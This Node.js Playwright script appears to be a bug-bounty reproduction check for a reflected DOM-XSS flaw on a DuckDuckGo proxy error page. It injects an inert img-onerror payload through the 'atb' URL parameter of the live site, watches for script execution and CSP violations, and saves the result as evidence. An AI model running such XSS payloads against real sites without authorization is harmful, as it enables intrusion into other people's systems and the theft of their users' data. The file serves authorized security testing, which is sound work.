#!/usr/bin/env node
import fs from "node:fs/promises";
import { chromium } from "playwright";

const marker = "EXECUTED_20261226_50X_6D2F";
const injectedId = "ddg-50x-canary-6D2F";
const payload =
  "test\"><img id=" + injectedId +
  " src=x onerror=\"document.documentElement.dataset.ddg50x='" + marker + "'\">";
const target =
  "https://proxy.duckduckgo.com/50x.html?e=&atb=" +
  encodeURIComponent(payload);

const result = {
  test: "single inert DOM-XSS regression check on historical proxy 50x page",
  target,
  marker,
  status: null,
  contentType: null,
  contentSecurityPolicy: null,
  xContentTypeOptions: null,
  finalUrl: null,
  finalHost: null,
  payloadElementPresent: false,
  payloadReflected: false,
  scriptExecuted: false,
  cspViolations: [],
  error: null,
};

let browser;
try {
  browser = await chromium.launch({ headless: true });
  const context = await browser.newContext({
    ignoreHTTPSErrors: false,
    javaScriptEnabled: true,
    serviceWorkers: "block",
  });
  const page = await context.newPage();

  await page.addInitScript(() => {
    window.__ddgCspCanary = [];
    document.addEventListener("securitypolicyviolation", (event) => {
      window.__ddgCspCanary.push({
        directive: event.violatedDirective,
        blockedURI: event.blockedURI,
      });
    });
  });

  await page.route("https://proxy.duckduckgo.com/**", (route) =>
    route.continue({
      headers: {
        ...route.request().headers(),
        "x-bug-bounty": "HackerOne-vincent0714",
      },
    }),
  );

  const response = await page.goto(target, {
    waitUntil: "domcontentloaded",
    timeout: 45000,
  }).catch((error) => {
    result.error = String(error);
    return null;
  });

  if (response) {
    const headers = response.headers();
    result.status = response.status();
    result.contentType = headers["content-type"] ?? null;
    result.contentSecurityPolicy = headers["content-security-policy"] ?? null;
    result.xContentTypeOptions = headers["x-content-type-options"] ?? null;
  }
  result.finalUrl = page.url();
  try { result.finalHost = new URL(result.finalUrl).hostname; } catch {}

  await page.waitForTimeout(1500).catch(() => {});
  const state = await page.evaluate(({ marker, injectedId }) => ({
    payloadElementPresent: Boolean(document.getElementById(injectedId)),
    payloadReflected: document.documentElement?.outerHTML?.includes(injectedId) ?? false,
    scriptExecuted: document.documentElement?.dataset?.ddg50x === marker,
    cspViolations: window.__ddgCspCanary ?? [],
  }), { marker, injectedId }).catch((error) => {
    result.error = result.error ?? String(error);
    return null;
  });
  if (state) Object.assign(result, state);
} catch (error) {
  result.error = String(error);
} finally {
  if (browser) await browser.close();
}

result.classification = result.scriptExecuted
  ? "REFLECTED_SCRIPT_EXECUTED_ON_PROXY_DDG_ORIGIN"
  : result.payloadElementPresent || result.payloadReflected
    ? "PAYLOAD_REFLECTED_BUT_SCRIPT_NOT_EXECUTED"
    : "NOT_REPRODUCED";

await fs.mkdir("evidence", { recursive: true });
await fs.writeFile(
  "evidence/proxy-50x-xss-canary.json",
  JSON.stringify(result, null, 2) + "\n",
  "utf8",
);
console.log(JSON.stringify(result, null, 2));
